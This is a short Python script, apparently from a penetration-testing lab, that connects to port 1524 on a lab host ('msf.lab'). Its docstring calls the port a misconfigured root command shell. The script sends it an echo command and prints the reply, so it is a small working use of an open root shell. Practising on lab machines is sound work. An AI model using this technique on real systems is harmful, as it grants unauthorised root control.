""" 
Port 1524 listens for commands
They run as root due to a misconfiguration
Create a socket connection and then send for a code
Make sure to do it in loops to collect everything

"""
import socket

a = socket.create_connection(("msf.lab", 1524), 5)

# a.settimeout(2)
try:
    a.recv(4096).decode(errors="replace")
except socket.timeout:
    pass

# a.settimeout(2)
a.sendall(b"echo I CAN SEE YOU O-O\n")
while True:
    try:
        chunk = a.recv(4096)
    except socket.timeout:
        break
    if not chunk:
        break
    print (chunk.decode(errors="replace"))


